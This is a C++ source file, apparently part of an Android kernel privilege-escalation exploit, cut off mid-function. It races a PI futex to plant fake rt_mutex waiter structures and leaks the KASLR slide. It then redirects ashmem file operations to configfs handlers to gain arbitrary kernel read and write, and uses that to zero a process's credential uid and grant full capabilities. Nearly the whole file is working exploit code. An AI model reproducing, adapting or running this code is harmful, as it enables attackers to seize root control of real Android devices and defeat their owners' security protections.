#include "route/sigreturn_stack_route.h"

#include "route/route_lifecycle.hpp"
#include "route/sigreturn/sigreturn_state.h"

#include "support/status.hpp"

#include <cerrno>
#include <cstring>
#include <utility>

namespace lsprivilege::session {
    struct ExploitSession;
}

namespace lsprivilege::route::sigreturn_stack {
    namespace {
        bool layout_complete(const profile::SigreturnLayout &layout) noexcept {
            return layout.waiter_off.has_value() &&
                   layout.probe_low.has_value() && layout.probe_high.has_value() &&
                   layout.holder_get_fd_set_off.has_value() &&
                   layout.holder_core_select_off.has_value() &&
                   layout.holder_do_select_off.has_value() &&
                   layout.ashmem_misc_fops.has_value() &&
                   layout.ashmem_fops.has_value() &&
                   layout.cred_uid_off.has_value() &&
                   layout.cred_securebits_off.has_value() &&
                   layout.cred_caps_off.has_value() &&
                   layout.caps_slots.has_value() &&
                   layout.futex_wake_off.has_value() &&
                   layout.futex_wake_size.has_value() &&
                   layout.kaslr_align.has_value() &&
                   layout.configfs_read_off.has_value() &&
                   layout.configfs_write_off.has_value() &&
                   layout.ashmem_ioctl_off.has_value() &&
                   layout.ashmem_compat_ioctl_off.has_value() &&
                   layout.ashmem_mmap_off.has_value() &&
                   layout.ashmem_open_off.has_value() &&
                   layout.ashmem_release_off.has_value() &&
                   layout.noop_llseek_off.has_value();
        }

        [[maybe_unused]] bool layout_equal(const profile::SigreturnLayout &a,
                          const profile::SigreturnLayout &b) noexcept {
            return a.waiter_off == b.waiter_off &&
                   a.probe_low == b.probe_low &&
                   a.probe_high == b.probe_high &&
                   a.holder_get_fd_set_off == b.holder_get_fd_set_off &&
                   a.holder_core_select_off == b.holder_core_select_off &&
                   a.holder_do_select_off == b.holder_do_select_off &&
                   a.ashmem_misc_fops == b.ashmem_misc_fops &&
                   a.ashmem_fops == b.ashmem_fops &&
                   a.cred_uid_off == b.cred_uid_off &&
                   a.cred_securebits_off == b.cred_securebits_off &&
                   a.cred_caps_off == b.cred_caps_off &&
                   a.caps_slots == b.caps_slots &&
                   a.futex_wake_off == b.futex_wake_off &&
                   a.futex_wake_size == b.futex_wake_size &&
                   a.kaslr_align == b.kaslr_align &&
                   a.configfs_read_off == b.configfs_read_off &&
                   a.configfs_write_off == b.configfs_write_off &&
                   a.ashmem_ioctl_off == b.ashmem_ioctl_off &&
                   a.ashmem_compat_ioctl_off == b.ashmem_compat_ioctl_off &&
                   a.ashmem_mmap_off == b.ashmem_mmap_off &&
                   a.ashmem_open_off == b.ashmem_open_off &&
                   a.ashmem_release_off == b.ashmem_release_off &&
                   a.noop_llseek_off == b.noop_llseek_off;
        }

        bool layout_valid(const profile::SigreturnLayout &layout) noexcept {
            if (!layout_complete(layout)) return false;
            /* value_or keeps the optional access explicit for clang-tidy; the
             * layout_complete gate above rejects every absent field. */
            const int32_t waiter_off = layout.waiter_off.value_or(-1);
            if (waiter_off < 0 ||
                static_cast<size_t>(waiter_off) + 0x50 > kOverlayBytes) {
                return false;
            }
            if (layout.probe_low.value_or(UINT64_MAX) >= layout.probe_high.value_or(0)) {
                return false;
            }
            if (layout.cred_uid_off.value_or(UINT32_MAX) > 0x1000 ||
                layout.cred_securebits_off.value_or(UINT32_MAX) > 0x1000 ||
                layout.cred_caps_off.value_or(UINT32_MAX) > 0x1000) {
                return false;
            }
            const uint32_t caps_slots = layout.caps_slots.value_or(0);
            if (caps_slots < 1 || caps_slots > 5) return false;
            const uint32_t wake_size = layout.futex_wake_size.value_or(0);
            if (wake_size == 0 || wake_size > 0x1000) return false;
            const uint64_t align = layout.kaslr_align.value_or(0);
            if (align < 0x1000 || (align & (align - 1)) != 0) return false;
            const auto nonzero = [](const std::optional<uint64_t> &value) {
                return value.value_or(0) != 0;
            };
            return nonzero(layout.holder_get_fd_set_off) &&
                   nonzero(layout.holder_core_select_off) &&
                   nonzero(layout.holder_do_select_off) &&
                   nonzero(layout.ashmem_misc_fops) && nonzero(layout.ashmem_fops) &&
                   nonzero(layout.futex_wake_off) && nonzero(layout.configfs_read_off) &&
                   nonzero(layout.configfs_write_off) && nonzero(layout.ashmem_ioctl_off) &&
                   nonzero(layout.ashmem_compat_ioctl_off) &&
                   nonzero(layout.ashmem_mmap_off) && nonzero(layout.ashmem_open_off) &&
                   nonzero(layout.ashmem_release_off) && nonzero(layout.noop_llseek_off);
        }
    } // namespace

    SigreturnStackRoute::SigreturnStackRoute(
        race::PiRace *race_context, const memory::WriteRequest *route_request,
        const profile::TargetProfile &profile_value,
        profile::SigreturnLayout route_layout,
        const std::array<int32_t, 3> &stdio_backup_value) noexcept
        : race(race_context),
          request(route_request),
          profile(profile_value),
          layout(route_layout) {
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            stdio_backup[fd] = support::BorrowedFd(stdio_backup_value[fd]);
        }
        status.code = ROUTE_RETRYABLE;
    }

    int32_t SigreturnStackRoute::fail(int32_t step, int32_t error_number) noexcept {
        status.step = step;
        status.error_number = error_number;
        return -1;
    }

#if !defined(__ANDROID__)
    int32_t SigreturnStackRoute::prepare() noexcept {
        if (!layout_valid(layout)) return fail(30, EINVAL);
        status.code = ROUTE_RETRYABLE;
        return 0;
    }

    RouteStatus SigreturnStackRoute::execute() noexcept {
        /* The vregs overlay and the perf stack leaks exist only in the Android
         * execution units; the host contract test exercises prepare/destroy. */
        status.code = ROUTE_UNSUPPORTED;
        return status;
    }

    void SigreturnStackRoute::disarm() noexcept {
        status.kernel_disarmed = 1;
    }

    void SigreturnStackRoute::destroy() noexcept {
        status.userspace_clean = 1;
        if (status.code != ROUTE_OK && status.kernel_disarmed) {
            status.code = ROUTE_FALLBACK_SAFE;
        }
    }

    /* Host contract stubs: the backend dataflow harness links these without
     * the Android execution units. */
    bool sigreturn_prepare(session::ExploitSession &) { return true; }
    bool sigreturn_write_handoff(session::ExploitSession &) { return true; }
    void sigreturn_finalize(session::ExploitSession &) {}
} // namespace lsprivilege::route::sigreturn_stack
#else
} // namespace lsprivilege::route::sigreturn_stack

/* ------------------------------------------------------------------------- */
/* Android execution                                                         */
/* ------------------------------------------------------------------------- */
#include <fcntl.h>
#include <pthread.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/select.h>
#include <signal.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#include <linux/futex.h>
#include <linux/perf_event.h>
#include <ucontext.h>

#include <atomic>
#include <cstdarg>
#include <cstdio>
#include <ctime>
#include <optional>
#include <string>

#include "common.h"
#include "kernel/target.h"
#include "race/threads.hpp"
#include "route/sigreturn/kaslr_slide.h"
#include "route/select_stack_write.h"
#include "session/exploit_session.hpp"
#include "session/runtime_config.h"
#include "session/session_markers.h"
#include "support/decls.hpp"
#include "support/native_resource.hpp"

using namespace lsprivilege;

namespace lsprivilege::route {
    static std::array<int32_t, 3> standard_io_backup = {-1, -1, -1};

    const std::array<int32_t, 3> &standard_io_backup_snapshot(void) {
        return standard_io_backup;
    }

    void reserve_standard_io(void) {
        for (int32_t fd = 0; fd < static_cast<int32_t>(standard_io_backup.size()); fd++) {
            if (standard_io_backup[static_cast<size_t>(fd)] >= 0) continue;
            int32_t backup = fcntl(fd, F_DUPFD, kernel::PSELECT_ROUTE_NFDS + 64);
            if (backup < 0) {
                pr_warning("standard io backup failed fd=%d errno=%d\n", fd, errno);
            } else {
                standard_io_backup[static_cast<size_t>(fd)] = backup;
            }
        }
    }
} // namespace lsprivilege::route

namespace lsprivilege::route::sigreturn_stack {
    namespace {
#ifndef ASHMEM_NAME_LEN
#define ASHMEM_NAME_LEN 256
#define __ASHMEMIOC 0x77
#define ASHMEM_SET_NAME _IOW(__ASHMEMIOC, 1, char[ASHMEM_NAME_LEN])
#endif

        /* configfs buffer layout reached through the fake ashmem name prefix.
         * 4.14 kernel ABI: prefix 11 bytes, then struct configfs_buffer. */
        constexpr size_t kAshmemNamePrefix = 11;
        constexpr size_t kCfgPageOff = 0x10;
        constexpr size_t kCfgMutexOwnerOff = 0x20;
        constexpr size_t kCfgMutexWaitLockOff = 0x28;
        constexpr size_t kCfgNeedsReadFillOff = 0x40;
        constexpr size_t kCfgBinBufferOff = 0x48;
        constexpr size_t kCfgBinBufferSizeOff = 0x50;
        constexpr size_t kCfgCbMaxSizeOff = 0x54;

        constexpr int32_t kAcquireCandidates = 64;
        constexpr int32_t kSigreturnAttempts = 8;
        constexpr uint32_t kFakeWaiterPrio = 130;
        constexpr uint64_t kSpinMax = 2000000000ULL;

        void build_overlay(uintptr_t base, uintptr_t value, uintptr_t target) {
            const int32_t waiter_off = state().layout.waiter_off.value_or(-1);
            if (waiter_off < 0 || static_cast<size_t>(waiter_off) + 0x50 > kOverlayBytes)
                return;
            unsigned char *p = state().overlay;
            memset(p, 0, kOverlayBytes);
            const uintptr_t lock = base;
            const uintptr_t w0 = base + 0x40;
            /* fake rt_mutex */
            put64(p, 0x00, 0);
            put64(p, 0x08, w0);
            put64(p, 0x10, w0);
            put64(p, 0x18, 0);
            /* fake top waiter W0 */
            put64(p, 0x40, 1);
            put64(p, 0x48, 0);
            put64(p, 0x50, 0);
            put64(p, 0x58, w0 + 0x18);
            put64(p, 0x60, 0);
            put64(p, 0x68, 0);
            put64(p, 0x70, 0);
            put64(p, 0x78, lock);
            put32(p, 0x80, 100);
            put64(p, 0x88, 0);
            /* blocked waiter */
            const size_t o = static_cast<size_t>(waiter_off);
            put64(p, o + 0x00, value);
            put64(p, o + 0x08, 0);
            put64(p, o + 0x10, target);
            put64(p, o + 0x18, value);
            put64(p, o + 0x20, 0);
            put64(p, o + 0x28, target);
            put64(p, o + 0x30, 0);
            put64(p, o + 0x38, lock);
            put32(p, o + 0x40, kFakeWaiterPrio);
            put64(p, o + 0x48, 0);
        }

        bool wait_consumer(race::PiRace *race, int32_t sequence) {
            race->consumer_go.store(sequence);
            uint64_t spins = 0;
            while (race->consumer_go.load() != 0 && spins < kSpinMax) {
                __asm__ volatile("yield" ::: "memory");
                spins++;
            }
            return race->consumer_go.load() == 0;
        }

        bool arm_and_walk(race::PiRace *race, uintptr_t base, uintptr_t value,
                          uintptr_t target, int32_t sequence) {
            build_overlay(base, value, target);
            sigreturn_fire();
            return wait_consumer(race, sequence);
        }

        int32_t open_ashmem_path() {
            if (state().ashmem_path[0]) return 0;
            char boot_id[128]{};
            const int32_t fd = open("/proc/sys/kernel/random/boot_id",
                                    O_RDONLY | O_CLOEXEC);
            if (fd >= 0) {
                const ssize_t n = read(fd, boot_id, sizeof(boot_id) - 1);
                close(fd);
                if (n > 0) {
                    boot_id[n] = 0;
                    boot_id[strcspn(boot_id, "\r\n")] = 0;
                    char path[256];
                    snprintf(path, sizeof(path), "/dev/ashmem%s", boot_id);
                    const int32_t probe = open(path, O_RDWR | O_CLOEXEC);
                    if (probe >= 0) {
                        close(probe);
                        snprintf(state().ashmem_path.data(), state().ashmem_path.size(),
                                 "%s", path);
                        return 0;
                    }
                }
            }
            snprintf(state().ashmem_path.data(), state().ashmem_path.size(), "%s",
                     "/dev/ashmem");
            return access(state().ashmem_path.data(), R_OK) == 0 ? 0 : -1;
        }

        int32_t open_ashmem_device() {
            if (open_ashmem_path() != 0) return -1;
            return open(state().ashmem_path.data(), O_RDWR | O_CLOEXEC);
        }

        bool set_name_blob(int32_t fd, const unsigned char *blob, size_t len) {
            char name[ASHMEM_NAME_LEN];
            memset(name, 0x41, sizeof(name));
            for (size_t i = 0; i < len; i++) name[i] = blob[i] ? static_cast<char>(blob[i]) : 1;
            name[len] = 0;
            if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return false;
            for (size_t i = len; i > 0; i--) {
                if (blob[i - 1] != 0) continue;
                memset(name, 0x41, sizeof(name));
                for (size_t j = 0; j < i - 1; j++)
                    name[j] = blob[j] ? static_cast<char>(blob[j]) : 1;
                name[i - 1] = 0;
                if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return false;
            }
            return true;
        }

        ssize_t configfs_write_once(int32_t fd, uintptr_t target,
                                    const void *data, size_t len) {
            unsigned char blob[128]{};
            put64(blob, kCfgBinBufferOff - kAshmemNamePrefix, target);
            put32(blob, kCfgBinBufferSizeOff - kAshmemNamePrefix,
                  static_cast<uint32_t>(len));
            put32(blob, kCfgCbMaxSizeOff - kAshmemNamePrefix, 0);
            if (!set_name_blob(fd, blob, sizeof(blob))) return -1;
            return pwrite(fd, data, len, 0);
        }

        ssize_t configfs_read_once(int32_t fd, uintptr_t target, void *data,
                                   size_t len) {
            unsigned char blob[128]{};
            put64(blob, kCfgPageOff - kAshmemNamePrefix, target);
            put32(blob, kCfgNeedsReadFillOff - kAshmemNamePrefix, 0);
            /* configfs_read_file locks buffer->mutex; zero owner/wait_lock. */
            for (size_t i = 0; i < 12; i++) {
                blob[kCfgMutexOwnerOff - kAshmemNamePrefix + i] = 0;
                blob[kCfgMutexWaitLockOff - kAshmemNamePrefix + i] = 0;
            }
            if (!set_name_blob(fd, blob, sizeof(blob))) return -1;
            return pread(fd, data, len, 0);
        }

        bool read_u64(int32_t fd, uintptr_t target, uint64_t *value) {
            return configfs_read_once(fd, target, value, sizeof(*value)) ==
                   static_cast<ssize_t>(sizeof(*value));
        }

        bool write_bytes(int32_t fd, uintptr_t target, const void *data, size_t len) {
            return configfs_write_once(fd, target, data, len) ==
                   static_cast<ssize_t>(len);
        }

        bool acquire_channel(uintptr_t misc_fops, uintptr_t real_fops) {
            int32_t fd = -1;
            for (int32_t attempt = 0; attempt < kAcquireCandidates; attempt++) {
                if (state().candidate_count >=
                    static_cast<int32_t>(state().candidates.size())) {
                    break;
                }
                const int32_t candidate = open_ashmem_device();
                if (candidate < 0) break;
                state().candidates[static_cast<size_t>(state().candidate_count++)] =
                        candidate;
                uint64_t got = 0;
                const bool read_ok = read_u64(candidate, misc_fops, &got);
                if (!read_ok || got != state().holder_table.load()) {
                    continue;
                }
                fd = candidate;
                break;
            }
            if (fd < 0) return false;
            const uint64_t noop = image_alias(state().layout.noop_llseek_off.value_or(0));
            (void) write_bytes(fd, state().holder_table.load() +
                                        static_cast<uintptr_t>(kFopsWordLlseek * 8),
                               &noop, sizeof(noop));
            if (!write_bytes(fd, misc_fops, &real_fops, sizeof(real_fops)))
                return false;
            uint64_t back = 0;
            if (!read_u64(fd, misc_fops, &back) || back != real_fops) return false;
            state().channel_fd = fd;
            pr_success("sigreturn channel fd=%d table=%016zx\n", fd,
                       static_cast<size_t>(state().holder_table.load()));
            return true;
        }

        bool install_channel(race::PiRace *race, int32_t *calls_out,
                             int32_t *successes_out) {
            if (state().channel_fd >= 0) return true;
            if (!start_holder()) {
                pr_error("sigreturn holder start failed\n");
                return false;
            }
            sigreturn_install();
            const uintptr_t base = sigprobe_base();
            if (!base) {
                pr_error("sigreturn stack-base probe failed\n");
                return false;
            }
            const uintptr_t misc = image_alias(state().layout.ashmem_misc_fops.value_or(0));
            const uintptr_t real = image_alias(state().layout.ashmem_fops.value_or(0));
            int32_t calls = 0;
            int32_t successes = 0;
            for (int32_t attempt = 1; attempt <= kSigreturnAttempts; attempt++) {
                const bool armed = arm_and_walk(
                    race, base, state().holder_table.load(), misc, attempt);
                calls = race->consumer_calls.load();
                successes = race->consumer_success.load();
                if (!armed) break;
                if (calls > 0 && successes > 0) break;
            }
            if (calls_out) *calls_out = calls;
            if (successes_out) *successes_out = successes;
            const bool acquired = acquire_channel(misc, real);
            if (acquired) return true;
            /* The global fops may still point at the holder table. Restore it
             * with the same primitive before reporting the missed race. */
            (void) arm_and_walk(race, base, real, misc, kSigreturnAttempts + 1);
            return false;
        }

        uintptr_t find_task_by_pid(pid_t pid) {
            if (state().channel_fd < 0) return 0;
            const profile::kernel_offsets *values =
                    session::g_exploit_session.profile.values();
            if (!values) return 0;
            const uintptr_t tasks_off = values->task.tasks;
            const uintptr_t pid_off = values->task.pid;
            const uintptr_t init_tasks =
                    image_alias(values->offsets.init_task + tasks_off);
            uint64_t next = 0;
            if (!read_u64(state().channel_fd, init_tasks, &next)) return 0;
            for (int32_t i = 0; i < 8192 && next && next != init_tasks; i++) {
                const uintptr_t task = next - tasks_off;
                uint32_t found = 0;
                if (configfs_read_once(state().channel_fd, task + pid_off, &found,
                                       sizeof(found)) ==
                            static_cast<ssize_t>(sizeof(found)) &&
                    found == static_cast<uint32_t>(pid)) {
                    return task;
                }
                if (!read_u64(state().channel_fd, next, &next)) break;
            }
            return 0;
        }

        bool apply_request(int32_t fd, const memory::WriteRequest &request) {
            if (request.mode == memory::WriteMode::Disabled) return false;
            if (request.mode == memory::WriteMode::Zero) {
                if (request.preserve_child) {
                    const uint8_t zero = 0;
                    return write_bytes(fd, request.target, &zero, sizeof(zero));
                }
                const uint64_t zeros[1] = {0};
                return write_bytes(fd, request.target, zeros, sizeof(zeros));
            }
            if (request.mode == memory::WriteMode::Credential) {
                uint64_t cred = 0;
                if (!read_u64(fd, request.target, &cred) || !is_kernel_ptr(cred)) {
                    return false;
                }
                uint8_t zero_uid[32]{};
                if (!write_bytes(fd, cred + state().layout.cred_uid_off.value_or(0), zero_uid,
                                 sizeof(zero_uid))) {
                    return false;
                }
                const uint32_t zero_secbits = 0;
                if (!write_bytes(fd, cred + state().layout.cred_securebits_off.value_or(0),
                                 &zero_secbits, sizeof(zero_secbits))) {
                    return false;
                }
                const uint64_t full = ~0ULL;
                const uint32_t slots = state().layout.caps_slots.value_or(0);
                for (uint32_t i = 0; i < slots && i < 5; i++) {
                    if (!write_bytes(fd, cred + state().layout.cred_caps_off.value_or(0) +
                                             8 + static_cast<uintptr_t>(i) * 8,
                                     &full, sizeof(full))) {
                        return false;
                    }
                }
                uint32_t uid = 1;
                const ssize_t uid_read =
                        configfs_read_once(fd, cred + state().layout.cred_uid_off.value_or(0), &uid,
                                           sizeof(uid));
                if (uid_read != static_cast<ssize_t>(sizeof(uid)) || uid != 0) {
                    return false;
                }
                return true;
            }
            return false;
        }

        /* Only called after sigreturn_prepare() confirmed the layout is not
         * published yet; publishing again with a different geometry is the
         * route's step-31 rejection. */
        void store_runtime_state(const profile::TargetProfile &profile,
                                 const profile::SigreturnLayout &layout) {
            state().layout = layout;
            state().image_base =
                    profile.image_text_base(kernel::KIMAGE_TEXT_BASE) + state().slide;
            state().layout_published.store(true, std::memory_order_release);
        }

        bool read_boot_id_u64(uintptr_t *leaked_out) {
            if (!leaked_out) return false;
            char buf[128]{};
            support::UniqueFd fd(open("/proc/sys/kernel/random/boot_id",
                                      O_RDONLY | O_CLOEXEC));
            if (!fd.valid()) {
                pr_warning("select boot_id open errno=%d\n", errno);
                return false;
            }
            const ssize_t n = read(fd.get(), buf, sizeof(buf) - 1);
            if (n <= 0) {
                pr_warning("select boot_id read errno=%d\n", errno);
                return false;
            }
            buf[n] = 0;
            unsigned char raw[16]{};
            int32_t raw_count = 0;
            int32_t nibble = -1;
            for (ssize_t i = 0; i < n && raw_count < 16; i++) {
                const char c = buf[i];
                int32_t v = -1;
                if (c >= '0' && c <= '9') v = c - '0';
                else if (c >= 'a' && c <= 'f') v = c - 'a' + 10;
                else if (c >= 'A' && c <= 'F') v = c - 'A' + 10;
                if (v < 0) continue;
                if (nibble < 0) {
                    nibble = v;
                } else {
                    raw[raw_count++] = static_cast<unsigned char>((nibble << 4) | v);
                    nibble = -1;
                }
            }
            if (raw_count < 8) {
                pr_warning("select boot_id short parse raw=%d\n", raw_count);
                return false;
            }
            uint64_t leaked = 0;
            for (int32_t i = 0; i < 8; i++) {
                leaked |= static_cast<uint64_t>(raw[i]) << (i * 8);
            }
            *leaked_out = static_cast<uintptr_t>(leaked);
            return true;
        }

        bool install_channel_select_impl() {
            const profile::SigreturnLayout layout = state().layout;
            const uint64_t misc_off = layout.ashmem_misc_fops.value_or(0);
            const uint64_t fops_off = layout.ashmem_fops.value_or(0);
            const uint64_t noop_off = layout.noop_llseek_off.value_or(0);
            if (!misc_off || !fops_off || !noop_off || !state().image_base) {
                pr_warning("select channel missing layout or image base\n");
                return false;
            }
            const uintptr_t misc_image = image_alias(misc_off);
            const uintptr_t real_fops = image_alias(fops_off);
            for (int32_t attempt = 1; attempt <= 8; attempt++) {
                route::SelectWriteResult wres{};
                if (!route::select_stack_write(
                        session::g_exploit_session,
                        image_alias(static_cast<uint64_t>(misc_off)), 0, true, true,
                        state().image_base, state().select_mm_hint, &wres)) {
                    pr_warning("select fops write attempt %d failed\n", attempt);
                    continue;
                }
                const int32_t start_count = state().candidate_count;
                int32_t fd = -1;
                uint64_t got = 0;
                for (int32_t c = 0; c < kAcquireCandidates; c++) {
                    if (state().candidate_count >=
                        static_cast<int32_t>(state().candidates.size())) {
                        break;
                    }
                    const int32_t candidate = open_ashmem_device();
                    if (candidate < 0) break;
                    state().candidates[static_cast<size_t>(
                            state().candidate_count++)] = candidate;
                    got = 0;
                    if (read_u64(candidate, misc_image, &got) &&
                        got == wres.fake_fops) {
                        fd = candidate;
                        break;
                    }
                }
                if (fd < 0) {
                    pr_warning("select channel acquire failed attempt=%d\n", attempt);
                    for (int32_t i = start_count; i < state().candidate_count; i++) {
                        if (state().candidates[static_cast<size_t>(i)] >= 0) {
                            close(state().candidates[static_cast<size_t>(i)]);
                            state().candidates[static_cast<size_t>(i)] = -1;
                        }
                    }
                    state().candidate_count = start_count;
                    continue;
                }

                const uint64_t noop =
                        static_cast<uint64_t>(image_alias(noop_off));
                const bool repaired =
                        write_bytes(fd, wres.fake_fops + 8, &noop, sizeof(noop));
                const uint64_t real = static_cast<uint64_t>(real_fops);
                const bool restored =
                        write_bytes(fd, misc_image, &real, sizeof(real));
                uint64_t back = 0;
                const bool misc_ok = restored &&
                        read_u64(fd, misc_image, &back) && back == real;
                if (!repaired) {
                    pr_warning("select channel llseek repair failed errno=%d\n", errno);
                }
                if (!misc_ok) {
                    pr_warning("select channel restore failed misc=%d errno=%d\n",
                               misc_ok ? 1 : 0, errno);
                }
                state().channel_fd = fd;
                state().select_fake_fops = wres.fake_fops;
                pr_success("select channel fd=%d table=%016zx\n", fd,
                           static_cast<size_t>(wres.fake_fops));
                /* The KASLR helper parked with its mm->mmap redirected at a
                 * fake VMA list in the SKB payload page.  If Android's
                 * phantom-process killer or LMK later kills it, exit_mmap()
                 * would walk those fake VMAs and panic.  Now that the channel
                 * can write arbitrary kernel memory, clear mm->mmap so the
                 * helper can be killed and reaped safely, releasing all its
                 * pinned SKB pages and sockets. */
                if (state().select_mm_hint) {
                    const pid_t helper = state().select_helper_pid;
                    bool helper_alive = false;
                    if (helper > 0) {
                        int32_t status = 0;
                        const pid_t w = waitpid(helper, &status, WNOHANG);
                        if (w == 0) {
                            helper_alive = true;
                        } else if (w > 0) {
                            pr_warning("select helper exited before reap pid=%d\n", helper);
                        }
                    }
                    if (helper_alive) {
                        /* Recover the original VMA head from the still-intact
                         * mm_rb tree (leftmost node), then restore mm->mmap
                         * before killing the helper.  Letting exit_mmap() run
                         * normally frees page tables and flushes its ASID/TLB;
                         * merely NULLing mm->mmap leaks them and can leave
                         * stale TLB entries if the ASID is recycled later. */
                        uint64_t root_node = 0;
                        bool restorable = read_u64(
                                fd, state().select_mm_hint + 8, &root_node) &&
                                root_node != 0;
                        uint64_t node = root_node;
                        for (int32_t depth = 0; restorable && depth < 256; depth++) {
                            uint64_t left = 0;
                            if (!read_u64(fd, static_cast<uintptr_t>(node) + 0x10, &left)) {
                                restorable = false;
                                break;
                            }
                            if (left == 0) break;
                            node = left;
                        }
                        uintptr_t original_mmap = 0;
                        if (restorable && node != 0) {
                            const uintptr_t candidate =
                                    static_cast<uintptr_t>(node) - 0x20; /* vm_rb */
                            uint64_t owner_mm = 0;
                            if (read_u64(fd, candidate + 0x40, &owner_mm) &&
                                owner_mm == state().select_mm_hint) {
                                original_mmap = candidate;
                            } else {
                                restorable = false;
                            }
                        } else {
                            restorable = false;
                        }
                        if (!restorable) {
                            pr_warning("select helper mmap recovery failed; leaving helper parked\n");
                        } else if (!write_bytes(fd, state().select_mm_hint,
                                                &original_mmap,
                                                sizeof(original_mmap))) {
                            pr_warning("select helper mmap restore failed errno=%d\n", errno);
                        } else {
                            state().select_mm_hint = 0;
                            (void) kill(helper, SIGKILL);
                            while (waitpid(helper, nullptr, 0) < 0 && errno == EINTR) {
                            }
                            pr_info("select helper restored mmap=%016zx reaped pid=%d\n",
                                    static_cast<size_t>(original_mmap), helper);
                        }
                    }
                    if (state().select_mm_hint == 0) {
                        state().select_helper_pid = -1;
                    }
                }
                return true;
            }
            return false;
        }
    } // namespace

    bool select_install_channel() {
        return install_channel_select_impl();
    }

    bool select_apply_request(const memory::WriteRequest &request) {
        if (state().channel_fd < 0) return false;
        return apply_request(state().channel_fd, request);
    }

    void select_finalize_channel() {
        route::select_stack_release_page();
    }

    int32_t SigreturnStackRoute::prepare() noexcept {
        if (!layout_valid(layout)) return fail(30, EINVAL);
        if (state().layout_published.load(std::memory_order_acquire) &&
            !layout_equal(state().layout, layout)) {
            return fail(31, EINVAL);
        }
        status.code = ROUTE_RETRYABLE;
        return 0;
    }

    RouteStatus SigreturnStackRoute::execute() noexcept {
        if (!request || !race) return status;
        if (state().image_base == 0) {
            /* The slide hook must run before the first write. */
            (void) fail(31, EINVAL);
            status.code = ROUTE_DIRTY_FAILURE;
            return status;
        }
        if (!install_channel(race, &calls, &successes)) {
            (void) fail(33, errno);
            status.code = ROUTE_RETRYABLE;
            return status;
        }
        if (!apply_request(state().channel_fd, *request)) {
            (void) fail(34, errno);
            status.code = ROUTE_RETRYABLE;
            return status;
        }
        if (getenv("LS_DUMP_MM")) {
            const uintptr_t self_task = find_task_by_pid(getpid());
            uint64_t mm = 0;
            uint64_t active_mm = 0;
            if (self_task && read_u64(state().channel_fd, self_task + 0x508, &mm) &&
                read_u64(state().channel_fd, self_task + 0x510, &active_mm)) {
                pr_info("DUMP self task=%016zx mm=%016llx active_mm=%016llx mod32k=%llx off896=%llx\n",
                        static_cast<size_t>(self_task),
                        static_cast<unsigned long long>(mm),
                        static_cast<unsigned long long>(active_mm),
                        static_cast<unsigned long long>(mm & 0x7fffULL),
                        static_cast<unsigned long long>((mm & 0x7fffULL) % 896ULL));
            } else {
                pr_warning("DUMP failed self_task=%zx\n", static_cast<size_t>(self_task));
            }
        }
        status.code = ROUTE_OK;
        status.step = 0;
        status.error_number = 0;
        return status;
    }

    void SigreturnStackRoute::disarm() noexcept {
        race->consumer_go.store(0);
        if (race->consumer_inflight.load() != 0) {
            for (int32_t i = 0; i < 2000 && race->consumer_inflight.load() != 0; i++) {
                usleep(1000);
            }
            consumer_stuck = race->consumer_inflight.load() != 0;
        }
        status.kernel_disarmed = !consumer_stuck;
    }

    void SigreturnStackRoute::destroy() noexcept {
        bool restored = true;
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            if (stdio_backup[fd].valid() &&
                dup2(stdio_backup[fd].get(), static_cast<int32_t>(fd)) < 0) {
                restored = false;
            }
        }
        status.userspace_clean = restored ? 1 : 0;
        if (!restored) {
            status.code = ROUTE_DIRTY_FAILURE;
            status.error_number = errno;
        } else if (status.code != ROUTE_OK && status.kernel_disarmed) {
            status.code = ROUTE_FALLBACK_SAFE;
        }
    }

    namespace {
        /* Waiter entry for the sigreturn middleware: parks on the PI futex,
         * then arms the vregs route when the requeue returns. */
        void *sigreturn_waiter_thread(void *arg) {
            auto *race = static_cast<race::PiRace *>(arg);
            support::disable_rseq_for_thread();
            const int32_t tid = static_cast<int32_t>(syscall(SYS_gettid));
            race->waiter_tid.store(tid);
            if (support::futex_op(&race->chain_futex, FUTEX_LOCK_PI, 0, nullptr,
                                  nullptr, 0) != 0) {
                pr_error("sigreturn waiter lock chain errno=%d\n", errno);
            }
            race->waiter_ready.store(1);
            while (!race->owner_started.load()) {
                usleep(session::g_exploit_session.profile
                               .race_state_poll_interval_us());
            }
            struct timespec timeout {};
            clock_gettime(CLOCK_MONOTONIC, &timeout);
            const uint64_t wait_ns =
                    static_cast<uint64_t>(session::g_exploit_session.profile
                                                  .race_route_wait_ms()) *
                    1000000ULL;
            timeout.tv_sec += static_cast<time_t>(wait_ns / 1000000000ULL);
            timeout.tv_nsec += static_cast<long>(wait_ns % 1000000000ULL);
            if (timeout.tv_nsec >= 1000000000L) {
                timeout.tv_sec++;
                timeout.tv_nsec -= 1000000000L;
            }
            race->waiter_waiting.store(1);
            support::futex_op(&race->wait_futex, FUTEX_WAIT_REQUEUE_PI, 0, &timeout,
                              &race->target_futex, 0);
            reserve_standard_io();
            SigreturnStackRoute context(
                race, race->request, session::g_exploit_session.profile,
                session::g_exploit_session.profile.sigreturn_layout(),
                standard_io_backup_snapshot());
            (void) run_route_lifecycle(context);
            race->route_status = context.status;
            race->route_done.store(1);
            support::futex_op(&race->chain_futex, FUTEX_UNLOCK_PI, 0, nullptr,
                              nullptr, 0);
            while (!race->owner_chain_done.load()) {
                usleep(session::g_exploit_session.profile
                               .race_state_poll_interval_us());
            }
            return nullptr;
        }
    } // namespace

    /* ---- Middleware policy hooks (Android execution units) ---- */
    bool sigreturn_prepare(session::ExploitSession &session) {
        const profile::SigreturnLayout layout = session.profile.sigreturn_layout();
        if (!layout_valid(layout)) {
            pr_error("sigreturn layout invalid\n");
            return false;
        }
        if (state().layout_published.load(std::memory_order_acquire)) {
            return layout_equal(state().layout, layout);
        }
        const sigreturn::SlideLeakConfig config{
            .image_text_base = static_cast<uintptr_t>(
                session.profile.image_text_base(kernel::KIMAGE_TEXT_BASE)),
            .futex_wake_off = layout.futex_wake_off.value_or(0),
            .futex_wake_size = layout.futex_wake_size.value_or(0),
            .kaslr_align = layout.kaslr_align.value_or(0),
        };
        std::optional<uintptr_t> slide;
        if (!config::runtime_config_snapshot().no_perf_chain) {
            slide = sigreturn::leak_kaslr_slide(config);
        }
        if (slide) {
            state().slide = *slide;
